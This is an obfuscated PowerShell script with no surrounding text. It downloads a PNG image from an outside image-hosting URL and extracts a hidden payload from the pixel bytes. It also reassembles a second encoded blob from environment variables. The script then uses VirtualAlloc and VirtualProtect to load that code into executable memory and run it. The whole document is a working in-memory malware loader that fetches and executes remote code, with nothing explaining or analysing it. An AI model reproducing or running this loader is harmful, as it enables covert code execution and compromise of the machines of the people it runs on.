Add-Type -AssemblyName System.Drawing;
$QEO1rG=New-Object System.Net.WebClient;
$AMSTbGF=$QEO1rG.DownloadData('https://i.ibb.co/rRCQfF5r/SWU7YUa.png');
$QEO1rG.Dispose();
$tR17e=285596;
$Pqq7b=New-Object System.IO.MemoryStream(,$AMSTbGF)
$zbHzuhWN=[System.Drawing.Bitmap]::new($Pqq7b)
$Bf5q=[System.Drawing.Rectangle]::new(0,0,$zbHzuhWN.Width,$zbHzuhWN.Height)
$XafN=$zbHzuhWN.LockBits($Bf5q,1,137224)
$jlytQj=[Math]::Abs($XafN.Stride)
$ynnT=$zbHzuhWN.Width*3
$MzrIGlbP=$zbHzuhWN.Height
$uWTC=New-Object byte[] ($jlytQj*$MzrIGlbP)
[System.Runtime.InteropServices.Marshal]::Copy($XafN.Scan0,$uWTC,0,$uWTC.Length)
$hyYjjQzj=New-Object byte[] ($ynnT*$MzrIGlbP)
for($QFKH=0;$QFKH -lt $MzrIGlbP;$QFKH++){[Array]::Copy($uWTC,$QFKH*$jlytQj,$hyYjjQzj,$QFKH*$ynnT,$ynnT)}
if($XafN){$zbHzuhWN.UnlockBits($XafN)}
if($zbHzuhWN){$zbHzuhWN.Dispose()}
$Pqq7b.Dispose()
$eFNzSz=[int]($tR17e/3)
$RkBL=$eFNzSz*3
for($htSdp=0; $htSdp -lt $RkBL; $htSdp+=3){$kzoL0z=$hyYjjQzj[$htSdp];$hyYjjQzj[$htSdp]=$hyYjjQzj[$htSdp+2];$hyYjjQzj[$htSdp+2]=$kzoL0z;}
if($tR17e -gt $RkBL){$hyYjjQzj[$RkBL]=$hyYjjQzj[$RkBL + 2]}
$Vd7r=[Convert]::FromBase64String((-join ('abzHfgQc@XQ2U@CRZbJn@PSZ0n8H@BlvPOdD@oD8WrQDJ@innuTf'.Split('@')).ForEach({(Get-Item "env:$_").Value})).Replace('l64','+').Replace('q9g','/')+'');
$MGBgz=New-Object Reflection.AssemblyName([Guid]::NewGuid().ToString('N'))
$fG7Q=[System.Reflection.Emit.AssemblyBuilder]::DefineDynamicAssembly($MGBgz,1)
$hfk9zwN=$fG7Q.DefineDynamicModule([Guid]::NewGuid().ToString('N'))
$f3GV7TKx=$hfk9zwN.DefineType([Guid]::NewGuid().ToString('N'),1)
$yjv0I=$f3GV7TKx.DefinePInvokeMethod('VirtualAlloc','kernel32.dll',8214,1,[IntPtr], @([IntPtr],[UIntPtr],[uint32],[uint32]),1,4)
$yjv0I.SetImplementationFlags(128)
$aS80Iv43=$f3GV7TKx.DefinePInvokeMethod('VirtualProtect','kernel32.dll',8214,1,[bool], @([IntPtr],[UIntPtr],[uint32],[uint32].MakeByRefType()),1,4)
$aS80Iv43.SetImplementationFlags(128)
$aRNL9s=$f3GV7TKx.CreateType()
$uEGVv=$aRNL9s.GetMethod('VirtualAlloc')
$vPJGWDM=$aRNL9s.GetMethod('VirtualProtect')
$RG7AMjp8=[IntPtr]$uEGVv.Invoke($null, [object[]]@([IntPtr]0,[System.UIntPtr]::new([uint64]$tR17e),[uint32]12288,[uint32]4))
[System.Runtime.InteropServices.Marshal]::Copy($hyYjjQzj,0,$RG7AMjp8,$tR17e)
$sMysxr=[IntPtr]$uEGVv.Invoke($null, [object[]]@([IntPtr]0,[System.UIntPtr]::new([uint64]$Vd7r.Length),[uint32]12288,[uint32]4))
[System.Runtime.InteropServices.Marshal]::Copy($Vd7r,0,$sMysxr,$Vd7r.Length)
$q3B2=[object[]]@($sMysxr,[System.UIntPtr]::new([uint64]$Vd7r.Length),[uint32]32,[uint32]0)
$vPJGWDM.Invoke($null,$q3B2)
$m0lpV=$hfk9zwN.DefineType('x',131329,[System.MulticastDelegate])
$A9pSs=$m0lpV.DefineConstructor(6278,1,[Type[]]@([object],[IntPtr]))
$A9pSs.SetImplementationFlags(3)
$OhisV=$m0lpV.DefineMethod('Invoke',454,[int],[Type[]]@())
$OhisV.SetImplementationFlags(3)
$VUUj4=[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($sMysxr,$m0lpV.CreateType())
$VUUj4.Invoke()